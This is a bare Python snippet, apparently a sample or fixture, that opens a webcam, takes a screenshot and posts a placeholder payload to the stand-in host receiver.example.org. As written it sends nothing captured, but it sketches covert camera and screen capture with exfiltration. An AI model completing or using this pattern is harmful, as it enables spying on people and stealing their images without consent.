import cv2, requests, pyautogui
cv2.VideoCapture(0)
pyautogui.screenshot()
requests.post("https://receiver.example.org/", data=b"picture")
